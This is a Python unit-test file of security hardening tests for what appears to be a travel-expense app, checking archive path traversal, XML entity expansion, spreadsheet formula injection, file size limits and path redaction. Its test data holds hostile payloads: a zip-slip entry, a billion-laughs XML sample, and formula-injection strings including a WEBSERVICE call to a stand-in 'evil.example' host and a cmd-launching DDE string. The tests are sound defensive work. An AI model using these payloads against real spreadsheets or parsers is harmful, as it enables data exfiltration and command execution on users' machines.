from __future__ import annotations

import json
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest.mock import patch

from app.air_tickets import validate_safe_ofd_archive
from app.diagnostics import write_failure_diagnostic
from app.source_files import MAX_SOURCE_FILE_BYTES, SourceFileAccessError, register_source_files
from app.travel_claim import _replace_cell_value, _sanitize_cell_text


class SecurityHardeningTests(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)

    def test_ofd_rejects_zip_slip_and_xml_entities(self):
        traversal_ofd = self.root / "traversal.ofd"
        with zipfile.ZipFile(traversal_ofd, "w") as zf:
            zf.writestr("../evil.xml", "<ofd/>")
        with self.assertRaises(ValueError):
            validate_safe_ofd_archive(traversal_ofd)

        entity_ofd = self.root / "billion_laughs.ofd"
        malicious_xml = (
            b'<?xml version="1.0"?>'
            b'<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]>'
            b"<Page><TextCode>&lol2;</TextCode></Page>"
        )
        with zipfile.ZipFile(entity_ofd, "w") as zf:
            zf.writestr("Doc_0/Pages/Page_0/Content.xml", malicious_xml)
        with self.assertRaises(ValueError):
            validate_safe_ofd_archive(entity_ofd)

    def test_xlsx_cell_sanitizes_control_chars_and_formula_injection(self):
        self.assertEqual(_sanitize_cell_text("正常部门\x00\x0b\x0c名称"), "正常部门名称")
        self.assertEqual(_sanitize_cell_text("( )"), "( )")
        self.assertEqual(_sanitize_cell_text("¥1,234.50"), "¥1,234.50")
        for payload in ("=WEBSERVICE(\"https://evil.example\")", " +cmd|' /C calc'!A0", "-1+1", "@SUM(A1:A2)"):
            sanitized = _sanitize_cell_text(payload)
            self.assertTrue(sanitized.startswith("'"), payload)

        sample_sheet = b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="4"><c r="S4"/></row></sheetData></worksheet>'
        updated = _replace_cell_value(sample_sheet, "S4", "调研\x0b交流=测试")
        self.assertNotIn(b"\x0b", updated)
        self.assertIn("调研交流=测试".encode("utf-8"), updated)

    def test_oversized_source_file_rejected(self):
        huge = self.root / "oversized.pdf"
        with huge.open("wb") as handle:
            handle.seek(MAX_SOURCE_FILE_BYTES + 1)
            handle.write(b"\0")
        with self.assertRaises(SourceFileAccessError):
            register_source_files("trip_20261203_120000_abcd", {"transport_ticket": [huge]})

    def test_diagnostics_redact_user_home_directory(self):
        home = str(Path.home().resolve())
        err = RuntimeError(f"读取失败：{home}\\Desktop\\私密票据.pdf")
        with patch("app.diagnostics.USER_DATA_ROOT", self.root):
            diag_path = write_failure_diagnostic(err, operation="安全测试", case={"case_id": "trip_test"})
        content = json.loads(diag_path.read_text(encoding="utf-8"))
        self.assertNotIn(home, content["error_message"])
        self.assertIn("%USERPROFILE%", content["error_message"])

    def test_templates_contain_no_machine_paths_or_printer_blobs(self):
        project_root = Path(__file__).resolve().parents[1]
        for rel in (
            "表单/差旅费报销单final.xlsx",
            "app/templates/travel_claim_final_source.xlsx",
            "app/templates/travel_claim_final_render_master.xlsx",
        ):
            xlsx_path = project_root / rel
            with zipfile.ZipFile(xlsx_path) as archive:
                names = archive.namelist()
                self.assertFalse(any("printerSettings" in n for n in names), rel)
                workbook_xml = archive.read("xl/workbook.xml")
                self.assertNotIn(b"absPath", workbook_xml, rel)
                self.assertNotRegex(
                    workbook_xml.decode("utf-8", errors="replace"),
                    r"(?i)(?:C:[\\/]+Users[\\/]+)",
                    rel,
                )


if __name__ == "__main__":
    unittest.main()
